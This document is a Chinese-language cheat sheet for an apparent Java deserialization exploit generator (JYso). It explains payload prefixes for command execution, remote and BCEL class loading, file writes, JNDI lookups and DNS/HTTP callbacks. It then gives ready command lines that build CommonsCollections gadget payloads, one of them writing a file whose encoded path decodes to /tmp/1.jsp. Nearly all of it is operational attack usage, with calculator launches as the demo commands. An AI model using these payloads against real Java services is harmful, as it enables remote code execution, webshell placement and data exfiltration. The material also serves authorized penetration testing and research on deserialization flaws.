# Payload 参数前缀语义

## 常见前缀

- `TS-<seconds>`：`Thread.sleep()` 延时探测
- `RC-<url>#<class>`：`URLClassLoader.loadClass()` 远程类加载
- `WF-<path-b64>#<content-b64>`：文件写入
- `PB-lin-<cmd-b64>` / `PB-win-<cmd-b64>`：`ProcessBuilder.start()`
- `SE-<js-or-cmd-b64>`：`ScriptEngineManager(...).eval()`
- `DL-<domain>`：DNS log
- `HL-<url>`：HTTP log
- `BC-<bcel>`：BCEL classloader
- `BC-EX-...` / `BC-LF-...`：BCEL 承载更高级能力
- `JD-<jndi-url>`：主动 `InitialContext.lookup()`
- `LF-<class-file-path>`：本地 class 文件加载与实例化
- 其他普通字符串：默认 `Runtime.getRuntime().exec()`

## Base64 规则

wiki 特别强调：

- `PB` 的系统命令建议先 Base64
- `WF` 的路径/内容需要按其格式编码
- `SE` 的脚本或命令建议先 Base64

## 示例

### 普通命令执行

```bash
java -jar JYso-<version>.jar -y -g cc1 -p 'open -a Calculator.app'
```

### ProcessBuilder

```bash
java -jar JYso-<version>.jar -y -g cc1 -p PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==
```

### DNSLOG

```bash
java -jar JYso-<version>.jar -y -g cc1 -p 'DL-xxx.org'
```

### ScriptEngine

```bash
java -jar JYso-<version>.jar -y -g cc1 -p 'SE-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA=='
```

### 文件写入

```bash
java -jar JYso-<version>.jar -y -g cc1 -p 'WF-L3RtcC8xLmpzcA==#<content-b64>'
```

### 主动触发 JNDI

```bash
java -jar JYso-<version>.jar -y -g cc1 -p 'JD-ldap://127.0.0.1:1389/Basic/Command/Base64/<cmd-b64>'
```

### 自定义 class

```bash
java -jar JYso-<version>.jar -y -g cc3 -p LF-/tmp/evil.class -f cc3.ser
```
